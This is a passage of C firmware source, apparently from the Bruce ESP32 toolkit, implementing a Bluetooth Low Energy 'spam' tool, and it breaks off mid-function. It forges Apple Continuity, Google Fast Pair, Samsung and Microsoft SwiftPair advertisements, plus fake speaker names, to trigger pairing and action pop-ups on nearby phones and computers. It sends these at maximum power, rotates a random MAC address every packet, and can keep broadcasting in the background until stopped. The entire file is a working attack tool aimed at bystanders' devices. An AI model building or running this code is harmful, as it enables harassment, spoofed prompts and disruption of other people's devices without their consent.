#include "bluetooth_beacon.h"

#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

#include "core_sdk/bluetooth.h"
#include "core_sdk/dialog.h"
#include "core_sdk/display.h"
#include "core_sdk/input.h"
#include "core_sdk/process.h"
#include "core_sdk/runtime.h"
#include "core_sdk/status_icon.h"
#include "core_sdk/stdio.h"
#include "esp_random.h"

/* Most custom names one `bluetooth beacon custom` run cycles through. */
#define BLUETOOTH_BEACON_MAX 32
/* Advertising-payload budget left for a device name: one PDU
 * (BRUCE_BLUETOOTH_ADV_DATA_MAX) minus a short AD header. */
#define BLUETOOTH_BEACON_NAME_MAX 24
/* One advertisement per device, this far apart, in both front ends. */
#define BLUETOOTH_BEACON_INTERVAL_MS 100u /* default delay between devices */
#define BLUETOOTH_BEACON_INTERVAL_MIN_MS 10u
#define BLUETOOTH_BEACON_INTERVAL_MAX_MS 5000u
#define BLUETOOTH_BEACON_STATUS_ICON_KEY "app.bt_beacon"

/* Which flavour of advertisement the spam sends. These mirror the device-
 * pairing pop-ups the legacy Bruce BLE spammer offered. ALL cycles through
 * the four vendor types; CUSTOM advertises caller-supplied names. */
typedef enum {
    BLUETOOTH_BEACON_ALL,
    BLUETOOTH_BEACON_WINDOWS,
    BLUETOOTH_BEACON_ANDROID,
    BLUETOOTH_BEACON_SAMSUNG,
    BLUETOOTH_BEACON_APPLE,        /* Continuity ProximityPair: "new device" pop-up */
    BLUETOOTH_BEACON_APPLE_ACTION, /* Continuity NearbyAction: iOS action modal */
    BLUETOOTH_BEACON_APPLE_LOST,   /* ProximityPair "Not your device" variant */
    BLUETOOTH_BEACON_SPEAKERS,     /* Named JBL-style speakers in the pairing list */
    BLUETOOTH_BEACON_IBEACON,
    BLUETOOTH_BEACON_CUSTOM,
} bluetooth_beacon_type_t;

typedef struct {
    bluetooth_beacon_type_t type;
    const char *names[BLUETOOTH_BEACON_MAX]; /* CUSTOM only. */
    size_t name_count;
    size_t index; /* Round counter: advances the ALL cycle and the custom-name cycle. */

    uint32_t interval_ms;                      /* Delay between advertised devices. */
    uint32_t mac_every;                        /* Rotate the random address every N rounds; 0 = never. */
    uint32_t mac_counter;                      /* Rounds since the address was last rotated. */
    uint8_t address[BRUCE_BLUETOOTH_ADDRESS_LEN];
    bool address_valid;
    bruce_bluetooth_tx_power_t tx_power;
} bluetooth_beacon_t;

/* Joke / meme names, as in legacy Bruce -- used for Windows SwiftPair prompts
 * and as the default pool for `custom` when no name is given. Kept within
 * BLUETOOTH_BEACON_NAME_MAX (24). */
static const char *const BLUETOOTH_BEACON_JOKE_NAMES[] = {
    "Never Gonna Give U Up", "Bill Nye's iPhone", "Skibidi Toilet",
    "67",                    "FBI Surveillance Van", "Loading...",
    "Tap to Setup",          "Free Airdrop",
};

/* JBL-style speaker names advertised (connectable, with a Complete Local Name)
 * so they show up by name in a phone's "pair new device" list. Each stays
 * within BLUETOOTH_BEACON_NAME_MAX (24). */
static const char *const BLUETOOTH_BEACON_SPEAKER_NAMES[] = {
    "JBL Flip 7",   "JBL Flip 6",      "JBL Charge 6",   "JBL Charge 5", "JBL Go 4",
    "JBL Clip 5",   "JBL Xtreme 4",    "JBL Pulse 5",    "JBL Boombox 3", "JBL PartyBox 320",
    "JBL Live 770NC", "JBL Tune 720BT", "JBL Wave Buds 2",
};

/* SwiftPair display names shown in the Windows "Add a device" pop-up. */
static const char *const BLUETOOTH_BEACON_WINDOWS_NAMES[] = {
    "iPhone", "Surface", "Galaxy", "Pixel", "Headphones", "Keyboard", "Mouse", "Speaker",
};

/* Google Fast Pair model IDs (24-bit, big-endian) that name a registered
 * device in the Android "device nearby" sheet. The sheet only appears for IDs
 * in Google's Nearby database, so this is the curated Flipper Zero / Bruce
 * list -- a random/stale ID shows nothing. */
static const uint32_t BLUETOOTH_BEACON_FASTPAIR_MODELS[] = {
    0x0001F0, 0x000047, 0x470000, 0x00000A, 0x0A0000, 0x00000B, 0x0B0000, 0x00000D, 0x000007, 0x070000,
    0x000009, 0x090000, 0x000048, 0x001000, 0x00B727, 0x01E5CE, 0x0200F0, 0x00F7D4, 0xF00002, 0xF00400,
    0x1E89A7, 0x0577B1, 0x05A9BC, 0xCD8256, 0x0000F0, 0xF00000, 0x821F66, 0xF52494, 0x718FA4, 0x0002F0,
    0x92BBBD, 0x000006, 0x060000, 0xD446A7, 0x2D7A23, 0x038B91, 0x02F637, 0x02D886, 0xF00001, 0xF00201,
    0xF00209, 0xF00205, 0xF00305, 0xF00E97, 0x04ACFC, 0x04AA91, 0x04AFB8, 0x05A963, 0x05AA91, 0x05C452,
    0x05C95C, 0x0602F0, 0x0603F0, 0x1E8B18, 0x1E955B, 0x06AE20, 0x06C197, 0x06C95C, 0x06D8FC, 0x0744B6,
    0x07A41C, 0x07C95C, 0x07F426, 0x0102F0, 0x054B2D, 0x0660D7, 0x0103F0, 0x0903F0, 0x9ADB11, 0x8B66AB,
    0xD99CA1, 0x77FF67, 0xAA187F, 0xDCE9EA, 0x87B25F, 0x1448C9, 0x13B39D, 0x7C6CDB, 0x005EF9, 0xE2106F,
    0xB37A62, 0x92ADC9,
};

/* Samsung Galaxy Watch model bytes shown in the Samsung pop-up. */
static const uint8_t BLUETOOTH_BEACON_SAMSUNG_MODELS[] = {
    0x1A, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08, 0x09, 0x0A, 0x0B, 0x0C, 0x11, 0x12, 0x13,
    0x14, 0x15, 0x16, 0x17, 0x18, 0x1B, 0x1C, 0x1D, 0x1E, 0x20, 0x21, 0x22, 0x23, 0x24, 0x25, 0x26,
    0x27, 0x28, 0x29, 0x2A, 0x30, 0x31, 0x32, 0x33, 0x34, 0x35, 0x40, 0x41, 0x42, 0x60, 0x61, 0x62,
};

/* Apple Continuity ProximityPair device IDs (AirPods, Beats, AirTag, ...),
 * ported from the Flipper Zero / Bruce apple_devices table. Each names the
 * device shown in the iOS pairing pop-up. */
static const uint16_t BLUETOOTH_BEACON_APPLE_DEVICES[] = {
    0x0E20, 0x1420, 0x2420, 0x2820, 0x2920, 0x2B20, 0x2C20, 0x0620, 0x0A20, 0x1020, 0x0055, 0x0030, 0x0220,
    0x0F20, 0x1320, 0x0320, 0x0B20, 0x0C20, 0x1120, 0x0520, 0x0920, 0x1720, 0x1220, 0x1620, 0x2520, 0x2620,
    0x2F20,
};

/* Apple Continuity NearbyAction action codes driving the iOS action modal
 * (Setup New Phone, Apple TV Setup, Transfer Number, ...). */
static const uint8_t BLUETOOTH_BEACON_APPLE_ACTIONS[] = {
    0x13, 0x24, 0x05, 0x27, 0x20, 0x19, 0x1E, 0x09, 0x2F, 0x02, 0x0B, 0x01, 0x06, 0x0D, 0x2B,
};

static uint32_t bluetooth_beacon__pick(size_t count) { return esp_random() % (uint32_t)count; }

/* A random device-ish or joke name, drawn from both pools. */
static const char *bluetooth_beacon__random_name(void) {
    size_t devices = sizeof(BLUETOOTH_BEACON_WINDOWS_NAMES) / sizeof(BLUETOOTH_BEACON_WINDOWS_NAMES[0]);
    size_t jokes = sizeof(BLUETOOTH_BEACON_JOKE_NAMES) / sizeof(BLUETOOTH_BEACON_JOKE_NAMES[0]);
    size_t pick = bluetooth_beacon__pick(devices + jokes);
    if (pick < devices) return BLUETOOTH_BEACON_WINDOWS_NAMES[pick];
    return BLUETOOTH_BEACON_JOKE_NAMES[pick - devices];
}

/* Microsoft SwiftPair: advertises a nearby-device name to Windows. */
static size_t bluetooth_beacon__build_windows(uint8_t *out) {
    const char *name = bluetooth_beacon__random_name();
    size_t name_len = strlen(name);
    if (name_len > BLUETOOTH_BEACON_NAME_MAX) name_len = BLUETOOTH_BEACON_NAME_MAX;
    size_t i = 0;
    out[i++] = (uint8_t)(6 + name_len); /* AD length */
    out[i++] = 0xFF;                    /* Manufacturer Specific Data */
    out[i++] = 0x06;                    /* Microsoft company ID (0x0006) */
    out[i++] = 0x00;
    out[i++] = 0x03; /* beacon subtype: pairing */
    out[i++] = 0x00; /* flags */
    out[i++] = 0x80; /* salt */
    memcpy(&out[i], name, name_len);
    i += name_len;
    return i;
}

/* Google Fast Pair: a model ID that triggers the Android device pop-up. */
static size_t bluetooth_beacon__build_android(uint8_t *out) {
    uint32_t model = BLUETOOTH_BEACON_FASTPAIR_MODELS[bluetooth_beacon__pick(
        sizeof(BLUETOOTH_BEACON_FASTPAIR_MODELS) / sizeof(BLUETOOTH_BEACON_FASTPAIR_MODELS[0])
    )];
    size_t i = 0;
    out[i++] = 0x02; /* AD: flags */
    out[i++] = 0x01;
    out[i++] = 0x06; /* LE General Discoverable, BR/EDR not supported */
    out[i++] = 0x03; /* AD: complete list of 16-bit service UUIDs */
    out[i++] = 0x03;
    out[i++] = 0x2C; /* Fast Pair UUID 0xFE2C (little-endian) */
    out[i++] = 0xFE;
    out[i++] = 0x06; /* AD: service data, 16-bit UUID */
    out[i++] = 0x16;
    out[i++] = 0x2C;
    out[i++] = 0xFE;
    out[i++] = (uint8_t)(model >> 16);
    out[i++] = (uint8_t)(model >> 8);
    out[i++] = (uint8_t)model;
    out[i++] = 0x02; /* AD: Tx power level */
    out[i++] = 0x0A;
    out[i++] = (uint8_t)((esp_random() % 120) - 100); /* randomised, as in Flipper/Bruce */
    return i;
}

/* Samsung Galaxy Watch pairing pop-up. */
static size_t bluetooth_beacon__build_samsung(uint8_t *out) {
    uint8_t model = BLUETOOTH_BEACON_SAMSUNG_MODELS[bluetooth_beacon__pick(
        sizeof(BLUETOOTH_BEACON_SAMSUNG_MODELS) / sizeof(BLUETOOTH_BEACON_SAMSUNG_MODELS[0])
    )];
    size_t i = 0;
    out[i++] = 0x0E; /* AD length */
    out[i++] = 0xFF; /* Manufacturer Specific Data */
    out[i++] = 0x75; /* Samsung company ID (0x0075) */
    out[i++] = 0x00;
    out[i++] = 0x01;
    out[i++] = 0x00;
    out[i++] = 0x02;
    out[i++] = 0x00;
    out[i++] = 0x01;
    out[i++] = 0x01;
    out[i++] = 0xFF;
    out[i++] = 0x00;
    out[i++] = 0x00;
    out[i++] = 0x43;
    out[i++] = model;
    return i;
}

/* Apple iBeacon with a random UUID/major/minor. */
static size_t bluetooth_beacon__build_ibeacon(uint8_t *out) {
    size_t i = 0;
    out[i++] = 0x02; /* AD: flags */
    out[i++] = 0x01;
    out[i++] = 0x1A;
    out[i++] = 0x1A; /* AD length */
    out[i++] = 0xFF; /* Manufacturer Specific Data */
    out[i++] = 0x4C; /* Apple company ID (0x004C) */
    out[i++] = 0x00;
    out[i++] = 0x02; /* iBeacon type */
    out[i++] = 0x15; /* iBeacon length */
    for (int k = 0; k < 16; ++k) out[i++] = (uint8_t)esp_random(); /* proximity UUID */
    out[i++] = (uint8_t)esp_random();                              /* major */
    out[i++] = (uint8_t)esp_random();
    out[i++] = (uint8_t)esp_random(); /* minor */
    out[i++] = (uint8_t)esp_random();
    out[i++] = 0xC5; /* measured power (-59 dBm) */
    return i;
}

/* Apple Continuity ProximityPair (AirPods/Beats/AirTag pop-up). prefix 0x07 is
 * the "new device" prompt, 0x01 the "Not your device" variant. Status, battery
 * and the 16-byte payload tail are random every packet, as in Flipper/Bruce.
 * Fills all 31 bytes, so there is no room for a Flags element. */
static size_t bluetooth_beacon__build_apple(uint8_t *out, uint8_t prefix) {
    uint16_t device = BLUETOOTH_BEACON_APPLE_DEVICES[bluetooth_beacon__pick(
        sizeof(BLUETOOTH_BEACON_APPLE_DEVICES) / sizeof(BLUETOOTH_BEACON_APPLE_DEVICES[0])
    )];
    size_t i = 0;
    out[i++] = 0x1E; /* AD length (30) */
    out[i++] = 0xFF; /* Manufacturer Specific Data */
    out[i++] = 0x4C; /* Apple company ID (0x004C) */
    out[i++] = 0x00;
    out[i++] = 0x07; /* Continuity type: ProximityPair */
    out[i++] = 0x19; /* Continuity length: 25 */
    out[i++] = prefix;
    out[i++] = (uint8_t)(device >> 8);
    out[i++] = (uint8_t)device;
    out[i++] = 0x55;             /* status */
    esp_fill_random(&out[i], 3); /* battery */
    i += 3;
    out[i++] = 0x00;              /* colour */
    out[i++] = 0x00;              /* reserved */
    esp_fill_random(&out[i], 16); /* "encrypted payload" */
    i += 16;
    return i; /* 31 */
}

/* Apple Continuity NearbyAction (iOS action modal: Setup New Phone, Apple TV
 * Setup, Transfer Number, ...). The flags tweaks per action mirror the Flipper
 * Zero reference that actually raises the pop-up. */
static size_t bluetooth_beacon__build_apple_action(uint8_t *out) {
    uint8_t action = BLUETOOTH_BEACON_APPLE_ACTIONS[bluetooth_beacon__pick(
        sizeof(BLUETOOTH_BEACON_APPLE_ACTIONS) / sizeof(BLUETOOTH_BEACON_APPLE_ACTIONS[0])
    )];
    uint8_t flags = 0xC0;
    if (action == 0x20 && (esp_random() % 2)) flags--;
    if (action == 0x09 && (esp_random() % 2)) flags = 0x40;
    size_t i = 0;
    out[i++] = 0x02; /* AD: flags */
    out[i++] = 0x01;
    out[i++] = 0x06;
    out[i++] = 0x0A; /* AD length: manufacturer data (10 bytes follow) */
    out[i++] = 0xFF;
    out[i++] = 0x4C; /* Apple company ID (0x004C) */
    out[i++] = 0x00;
    out[i++] = 0x0F; /* Continuity type: NearbyAction */
    out[i++] = 0x05; /* Continuity length */
    out[i++] = flags;
    out[i++] = action;
    esp_fill_random(&out[i], 3);
    i += 3;
    return i; /* 14 */
}

/* A plain advertised local name (the "custom" flavour). */
static size_t bluetooth_beacon__build_custom(uint8_t *out, const char *name) {
    size_t name_len = strlen(name);
    if (name_len > BLUETOOTH_BEACON_NAME_MAX) name_len = BLUETOOTH_BEACON_NAME_MAX;
    size_t i = 0;
    out[i++] = 0x02; /* AD: flags */
    out[i++] = 0x01;
    out[i++] = 0x06;
    out[i++] = (uint8_t)(name_len + 1); /* AD: complete local name */
    out[i++] = 0x09;
    memcpy(&out[i], name, name_len);
    i += name_len;
    return i;
}

/* Advertises one device for this round from a fresh random address. ALL
 * rotates through the vendor types; CUSTOM rotates through the names.
 * Returns the advertise result so the caller can notice the radio going
 * away. */
static bruce_result_t bluetooth_beacon__round(bluetooth_beacon_t *beacon) {
    bluetooth_beacon_type_t type = beacon->type;
    if (type == BLUETOOTH_BEACON_ALL) {
        /* The pop-up-raising types across the major platforms (iBeacon never
         * pops, so it stays out of the cycle). */
        static const bluetooth_beacon_type_t cycle[] = {
            BLUETOOTH_BEACON_WINDOWS, BLUETOOTH_BEACON_ANDROID,      BLUETOOTH_BEACON_SAMSUNG,
            BLUETOOTH_BEACON_APPLE,   BLUETOOTH_BEACON_APPLE_ACTION,
        };
        type = cycle[beacon->index % (sizeof(cycle) / sizeof(cycle[0]))];
    }

    uint8_t data[BRUCE_BLUETOOTH_ADV_DATA_MAX];
    size_t len;
    /* Device-pairing pop-ups react only to connectable advertisements; a
     * plain custom name or an iBeacon needs none. */
    bool connectable = true;
    switch (type) {
        case BLUETOOTH_BEACON_WINDOWS: len = bluetooth_beacon__build_windows(data); break;
        case BLUETOOTH_BEACON_ANDROID: len = bluetooth_beacon__build_android(data); break;
        case BLUETOOTH_BEACON_SAMSUNG: len = bluetooth_beacon__build_samsung(data); break;
        case BLUETOOTH_BEACON_APPLE: len = bluetooth_beacon__build_apple(data, 0x07); break;
        case BLUETOOTH_BEACON_APPLE_LOST: len = bluetooth_beacon__build_apple(data, 0x01); break;
        case BLUETOOTH_BEACON_APPLE_ACTION: len = bluetooth_beacon__build_apple_action(data); break;
        case BLUETOOTH_BEACON_SPEAKERS: {
            size_t count = sizeof(BLUETOOTH_BEACON_SPEAKER_NAMES) / sizeof(BLUETOOTH_BEACON_SPEAKER_NAMES[0]);
            len = bluetooth_beacon__build_custom(data, BLUETOOTH_BEACON_SPEAKER_NAMES[beacon->index % count]);
            break;
        }
        case BLUETOOTH_BEACON_CUSTOM: {
            const char *name = beacon->name_count > 0 ? beacon->names[beacon->index % beacon->name_count]
                                                      : "iPhone";
            len = bluetooth_beacon__build_custom(data, name);
            connectable = false;
            break;
        }
        case BLUETOOTH_BEACON_IBEACON:
        default:
            len = bluetooth_beacon__build_ibeacon(data);
            connectable = false;
            break;
    }
    beacon->index++;

    /* Rotate the random address every mac_every rounds (0 = keep one address
     * for the whole run). A fresh address makes each advert look like a new
     * device; a slower rotation mimics one device that keeps re-announcing. */
    bool rotate;
    if (!beacon->address_valid) rotate = true;
    else if (beacon->mac_every == 0) rotate = false;
    else rotate = (beacon->mac_counter % beacon->mac_every) == 0;
    if (rotate) {
        uint32_t a = esp_random();
        uint32_t b = esp_random();
        beacon->address[0] = (uint8_t)a;
        beacon->address[1] = (uint8_t)(a >> 8);
        beacon->address[2] = (uint8_t)(a >> 16);
        beacon->address[3] = (uint8_t)(a >> 24);
        beacon->address[4] = (uint8_t)b;
        beacon->address[5] = (uint8_t)(b >> 8);
        beacon->address_valid = true;
    }
    beacon->mac_counter++;
    return bluetooth__advertise_raw(beacon->address, data, len, connectable);
}

static const char *bluetooth_beacon__type_label(bluetooth_beacon_type_t type) {
    switch (type) {
        case BLUETOOTH_BEACON_WINDOWS: return "Windows";
        case BLUETOOTH_BEACON_ANDROID: return "Android";
        case BLUETOOTH_BEACON_SAMSUNG: return "Samsung";
        case BLUETOOTH_BEACON_APPLE: return "Apple";
        case BLUETOOTH_BEACON_APPLE_ACTION: return "Apple Action";
        case BLUETOOTH_BEACON_APPLE_LOST: return "Apple Lost";
        case BLUETOOTH_BEACON_SPEAKERS: return "JBL Speakers";
        case BLUETOOTH_BEACON_IBEACON: return "iBeacon";
        case BLUETOOTH_BEACON_CUSTOM: return "Custom";
        case BLUETOOTH_BEACON_ALL:
        default: return "All";
    }
}

static bool bluetooth_beacon__parse_type(const char *text, bluetooth_beacon_type_t *out_type) {
    if (strcmp(text, "all") == 0) *out_type = BLUETOOTH_BEACON_ALL;
    else if (strcmp(text, "windows") == 0) *out_type = BLUETOOTH_BEACON_WINDOWS;
    else if (strcmp(text, "android") == 0 || strcmp(text, "google") == 0)
        *out_type = BLUETOOTH_BEACON_ANDROID;
    else if (strcmp(text, "samsung") == 0) *out_type = BLUETOOTH_BEACON_SAMSUNG;
    else if (strcmp(text, "apple") == 0) *out_type = BLUETOOTH_BEACON_APPLE;
    else if (strcmp(text, "apple-action") == 0 || strcmp(text, "action") == 0)
        *out_type = BLUETOOTH_BEACON_APPLE_ACTION;
    else if (strcmp(text, "apple-lost") == 0 || strcmp(text, "lost") == 0)
        *out_type = BLUETOOTH_BEACON_APPLE_LOST;
    else if (strcmp(text, "speakers") == 0 || strcmp(text, "jbl") == 0)
        *out_type = BLUETOOTH_BEACON_SPEAKERS;
    else if (strcmp(text, "ibeacon") == 0) *out_type = BLUETOOTH_BEACON_IBEACON;
    else if (strcmp(text, "custom") == 0) *out_type = BLUETOOTH_BEACON_CUSTOM;
    else return false;
    return true;
}

static bruce_result_t bluetooth_beacon__poll(void *context, bool *out_complete) {
    (void)bluetooth_beacon__round((bluetooth_beacon_t *)context);
    *out_complete = false; /* Runs until the user stops it, never on its own. */
    return BRUCE_OK;
}

static bool bluetooth_beacon__pick_type(bluetooth_beacon_t *beacon, char *name_buffer, size_t name_capacity);

static bool bluetooth_beacon__is_foreground(void) {
    bruce_process_snapshot_t snapshot;
    bruce_process_id_t self = process__current_id();
    return self != BRUCE_PROCESS_ID_INVALID && process__snapshot(self, &snapshot) == BRUCE_OK &&
           snapshot.state == BRUCE_PROCESS_FOREGROUND;
}

static const char *bluetooth_beacon__tx_label(bruce_bluetooth_tx_power_t level) {
    switch (level) {
        case BRUCE_BLUETOOTH_TX_POWER_LOW: return "Low";
        case BRUCE_BLUETOOTH_TX_POWER_MEDIUM: return "Medium";
        case BRUCE_BLUETOOTH_TX_POWER_HIGH: return "High";
        case BRUCE_BLUETOOTH_TX_POWER_MAX:
        default: return "Max";
    }
}

/* Advances `value` to the next entry in `set` (wrapping), or to set[0] if it
 * is not present. Used to cycle the interval and MAC-rotation presets. */
static uint32_t bluetooth_beacon__cycle(uint32_t value, const uint32_t *set, size_t count) {
    for (size_t i = 0; i < count; ++i) {
        if (set[i] == value) return set[(i + 1) % count];
    }
    return set[0];
}

/* TX-power sub-menu, as in legacy Bruce's Config > TX Power: a Max/High/Medium/
 * Low list, starting on the current level. Applies the pick on confirm; a
 * cancel leaves the level unchanged. */
static void bluetooth_beacon__pick_power(bluetooth_beacon_t *beacon) {
    static const bruce_bluetooth_tx_power_t levels[] = {
        BRUCE_BLUETOOTH_TX_POWER_MAX, BRUCE_BLUETOOTH_TX_POWER_HIGH, BRUCE_BLUETOOTH_TX_POWER_MEDIUM,
        BRUCE_BLUETOOTH_TX_POWER_LOW,
    };
    const bruce_dialog_choice_t choices[] = {
        {.label = "Max",    .value = "max"   },
        {.label = "High",   .value = "high"  },
        {.label = "Medium", .value = "medium"},
        {.label = "Low",    .value = "low"   },
    };
    size_t count = sizeof(levels) / sizeof(levels[0]);
    size_t selected = 0;
    for (size_t i = 0; i < count; ++i) {
        if (levels[i] == beacon->tx_power) selected = i; /* start on the current level */
    }
    bruce_result_t result;
    do {
        result =
            dialog__choice_ex("TX power", "Select power", choices, count, &selected, BRUCE_DIALOG_WINDOW);
    } while (result == BRUCE_ERR_CANCELLED && display__await_redraw());
    if (result != BRUCE_OK) return;
    beacon->tx_power = levels[selected];
    (void)bluetooth__set_adv_tx_power(beacon->tx_power);
}

/* Live settings menu reached from the running screen: each row cycles its
 * value on select; "Back" returns. Advertising pauses only while this dialog
 * is open. */
static void bluetooth_beacon__settings(bluetooth_beacon_t *beacon) {
    static const uint32_t intervals[] = {20u, 50u, 100u, 250u, 500u, 1000u};
    static const uint32_t macs[] = {1u, 2u, 5u, 10u, 25u, 0u};
    for (;;) {
        char tx_row[28];
        char iv_row[28];
        char mac_row[28];
        snprintf(tx_row, sizeof(tx_row), "TX power: %s", bluetooth_beacon__tx_label(beacon->tx_power));
        snprintf(iv_row, sizeof(iv_row), "Interval: %u ms", (unsigned)beacon->interval_ms);
        if (beacon->mac_every == 0) snprintf(mac_row, sizeof(mac_row), "MAC: fixed");
        else if (beacon->mac_every == 1) snprintf(mac_row, sizeof(mac_row), "MAC: each packet");
        else snprintf(mac_row, sizeof(mac_row), "MAC: each %u", (unsigned)beacon->mac_every);

        const bruce_dialog_choice_t choices[] = {
            {.label = tx_row,  .value = "tx"                        },
            {.label = iv_row,  .value = "iv"                        },
            {.label = mac_row, .value = "mac"                       },
            {.label = "Back",  .value = "back", .icon_name = "arrow-left"},
        };
        size_t selected = 0;
        bruce_result_t result;
        do {
            result = dialog__choice_ex(
                "Beacon settings", "Select to change", choices, sizeof(choices) / sizeof(choices[0]),
                &selected, BRUCE_DIALOG_WINDOW
            );
        } while (result == BRUCE_ERR_CANCELLED && display__await_redraw());
        if (result != BRUCE_OK) return;

        const char *value = choices[selected].value;
        if (strcmp(value, "back") == 0) {
            return;
        } else if (strcmp(value, "tx") == 0) {
            bluetooth_beacon__pick_power(beacon);
            (void)input__flush();
        } else if (strcmp(value, "iv") == 0) {
            size_t n = sizeof(intervals) / sizeof(intervals[0]);
            beacon->interval_ms = bluetooth_beacon__cycle(beacon->interval_ms, intervals, n);
        } else if (strcmp(value, "mac") == 0) {
            size_t n = sizeof(macs) / sizeof(macs[0]);
            beacon->mac_every = bluetooth_beacon__cycle(beacon->mac_every, macs, n);
        }
    }
}

/* GUI front end. The poll callback advertises one device every interval while
 * the window is up. "Type" re-opens the picker to switch the spam type on the
 * fly; "Minimise" sends the app to the background and keeps advertising there,
 * until the user re-opens it (regains foreground) or the process is stopped;
 * "Stop" (or Back) ends the run. `name_buffer` backs a Custom name chosen
 * through "Type" and must outlive the run. */
static void bluetooth_beacon__gui(bluetooth_beacon_t *beacon, char *name_buffer, size_t name_capacity) {
    const bruce_dialog_choice_t choices[] = {
        {.label = "Stop",     .value = "stop",     .icon_name = "bluetooth" },
        {.label = "Type",     .value = "type",     .icon_name = "crosshairs"},
        {.label = "Settings", .value = "settings", .icon_name = "cog"       },
        {.label = "Minimise", .value = "min",      .icon_name = "arrow-down"},
    };
    bool minimised = false;
    for (;;) {
        if (minimised) {
            (void)bluetooth_beacon__round(beacon);
            (void)runtime__delay(beacon->interval_ms);
            if (bluetooth_beacon__is_foreground()) {
                minimised = false;
                (void)input__flush();
            }
            continue;
        }
        char subtitle[48];
        snprintf(subtitle, sizeof(subtitle), "%s spam", bluetooth_beacon__type_label(beacon->type));
        size_t selected = 0;
        bool complete = false;
        const bruce_dialog_options_t options = {
            .style = BRUCE_DIALOG_STYLE_WINDOW,
            .poll = bluetooth_beacon__poll,
            .poll_context = beacon,
            .poll_interval_ms = beacon->interval_ms,
            .out_poll_complete = &complete,
        };
        bruce_result_t result = dialog__choice_ex(
            "Bluetooth beacon", subtitle, choices, sizeof(choices) / sizeof(choices[0]), &selected, &options
        );
        if (result == BRUCE_ERR_CANCELLED && display__await_redraw()) {
            (void)input__flush();
            continue;
        }
        if (result == BRUCE_OK && strcmp(choices[selected].value, "type") == 0) {
            (void)bluetooth_beacon__pick_type(beacon, name_buffer, name_capacity);
            (void)input__flush();
            continue;
        }
        if (result == BRUCE_OK && strcmp(choices[selected].value, "settings") == 0) {
            bluetooth_beacon__settings(beacon);
            (void)input__flush();
            continue;
        }
        if (result == BRUCE_OK && strcmp(choices[selected].value, "min") == 0) {
            if (runtime__to_background() == BRUCE_OK) minimised = true;
            continue;
        }
        return; /* Stop selected, Back, or error. */
    }
}

/* Advertises one device, then waits up to the interval for a keypress; any
 * key or Ctrl-C (stdio__read returns BRUCE_ERR_CANCELLED) stops the run. */
static void bluetooth_beacon__tty(bluetooth_beacon_t *beacon) {
    stdio__printf(
        "%s BLE spam. Press any key or Ctrl-C to stop.\n", bluetooth_beacon__type_label(beacon->type)
    );
    for (;;) {
        bluetooth_beacon__round(beacon);
        char byte;
        size_t got = 0;
        bruce_result_t result = stdio__read(&byte, 1, beacon->interval_ms, &got);
        if (result == BRUCE_ERR_CANCELLED) break;
        if (result == BRUCE_OK && got > 0) break;
        /* BRUCE_ERR_TIMEOUT: nothing pressed, keep broadcasting. */
    }
}

/* GUI type picker, shown when `bluetooth beacon` is launched with no type and
 * reused by the running menu's "Type" action. Returns false (leaving `beacon`
 * untouched) if the user backs out; only a fully confirmed choice is
 * committed, so cancelling a live change keeps the current type. For Custom it
 * prompts for a name, stored in `name_buffer` (which must outlive the run).  */
static bool bluetooth_beacon__pick_type(bluetooth_beacon_t *beacon, char *name_buffer, size_t name_capacity) {
    const bruce_dialog_choice_t choices[] = {
        {.label = "All",          .value = "all"         },
        {.label = "Apple",        .value = "apple"       },
        {.label = "Apple Action", .value = "apple-action"},
        {.label = "Apple Lost",   .value = "apple-lost"  },
        {.label = "Windows",      .value = "windows"     },
        {.label = "Android",      .value = "android"     },
        {.label = "Samsung",      .value = "samsung"     },
        {.label = "JBL Speakers", .value = "speakers"    },
        {.label = "iBeacon",      .value = "ibeacon"     },
        {.label = "Custom",       .value = "custom"      },
    };
    size_t selected = 0;
    bruce_result_t result;
    do {
        result = dialog__choice_ex(
            "Bluetooth beacon", "Spam type", choices, sizeof(choices) / sizeof(choices[0]), &selected,
            BRUCE_DIALOG_WINDOW
        );
    } while (result == BRUCE_ERR_CANCELLED && display__await_redraw());
    if (result != BRUCE_OK) return false;

    bluetooth_beacon_type_t chosen;
    if (!bluetooth_beacon__parse_type(choices[selected].value, &chosen)) return false;
    if (chosen == BLUETOOTH_BEACON_CUSTOM) {
        if (dialog__text_input("Custom name", "Device name", "iPhone", false, name_buffer, name_capacity) !=
            BRUCE_OK) {
            return false;
        }
        if (name_buffer[0] == '\0') return false;
        beacon->type = BLUETOOTH_BEACON_CUSTOM;
        beacon->name_count = 0;
        beacon->names[beacon->name_count++] = name_buffer;
    } else {
        beacon->type = chosen;
        beacon->name_count = 0; /* drop any custom names from a previous choice */
    }
    return true;
}

/* Applies the --tx / --interval / --mac-every options onto `beacon`, over the
 * defaults already set by the caller. */
static void bluetooth_beacon__apply_options(ArgParser *parser, bluetooth_beacon_t *beacon) {
    const char *tx = ap_get_str_value(parser, "tx");
    if (tx != NULL && tx[0] != '\0') {
        if (strcmp(tx, "low") == 0) beacon->tx_power = BRUCE_BLUETOOTH_TX_POWER_LOW;
        else if (strcmp(tx, "medium") == 0 || strcmp(tx, "med") == 0)
            beacon->tx_power = BRUCE_BLUETOOTH_TX_POWER_MEDIUM;
        else if (strcmp(tx, "high") == 0) beacon->tx_power = BRUCE_BLUETOOTH_TX_POWER_HIGH;
        else beacon->tx_power = BRUCE_BLUETOOTH_TX_POWER_MAX;
    }
    int interval = ap_get_int_value(parser, "interval");
    if (interval > 0) {
        int min = (int)BLUETOOTH_BEACON_INTERVAL_MIN_MS;
        int max = (int)BLUETOOTH_BEACON_INTERVAL_MAX_MS;
        if (interval < min) interval = min;
        if (interval > max) interval = max;
        beacon->interval_ms = (uint32_t)interval;
    }
    int mac_every = ap_get_int_value(parser, "mac-every");
    if (mac_every >= 0) beacon->mac_every = (uint32_t)mac_every;
}

int bluetooth_beacon__run(ArgParser *parser) {
    bluetooth_beacon_t beacon = {0};
    bool gui = runtime__is_gui_requested();
    char name_buffer[BLUETOOTH_BEACON_NAME_MAX + 1] = {0};

    beacon.interval_ms = BLUETOOTH_BEACON_INTERVAL_MS;
    beacon.mac_every = 1; /* a fresh address every packet */
    beacon.tx_power = BRUCE_BLUETOOTH_TX_POWER_MAX;
    bluetooth_beacon__apply_options(parser, &beacon);

    int provided = ap_count_args(parser);
    if (provided > 0) {
        int first_name = 0;
        if (bluetooth_beacon__parse_type(ap_get_arg_at_index(parser, 0), &beacon.type)) {
            first_name = 1; /* a leading type keyword; names (if any) follow */
        } else {
